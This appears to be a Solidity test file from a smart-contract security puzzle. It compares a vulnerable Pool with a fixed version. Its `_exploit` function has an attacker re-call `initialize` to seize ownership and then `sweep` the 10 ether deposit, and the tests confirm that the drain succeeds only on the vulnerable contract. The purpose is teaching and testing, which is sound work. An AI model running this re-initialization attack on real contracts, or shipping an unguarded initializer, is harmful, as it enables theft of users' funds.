// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {Pool} from "../src/Pool.sol";
import {PoolFixed} from "../src/PoolFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IP { function initialize(address) external; function deposit() external payable; function sweep() external; }
contract Puzzle008Test {
    address owner = address(0xA11CE); address thief = address(0xBAD);
    function _deploy(bool f) internal returns (IP p) { p = f ? IP(address(new PoolFixed())) : IP(address(new Pool())); p.initialize(owner); p.deposit{value: 10 ether}(); }
    function _exploit(IP p) internal { vm.prank(thief); p.initialize(thief); vm.prank(thief); p.sweep(); }
    function test_exploitWorksOnVulnerable() public { IP p = _deploy(false); _exploit(p); require(thief.balance == 10 ether, "re-initialized and swept"); }
    function test_exploitFailsOnFixed() public { IP p = _deploy(true); try this.exploitExt(p) {} catch {} require(thief.balance == 0 && address(p).balance == 10 ether, "safe"); }
    function exploitExt(IP p) external { _exploit(p); }
    function _normal(IP p) internal { vm.prank(owner); p.sweep(); require(owner.balance == 10 ether, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
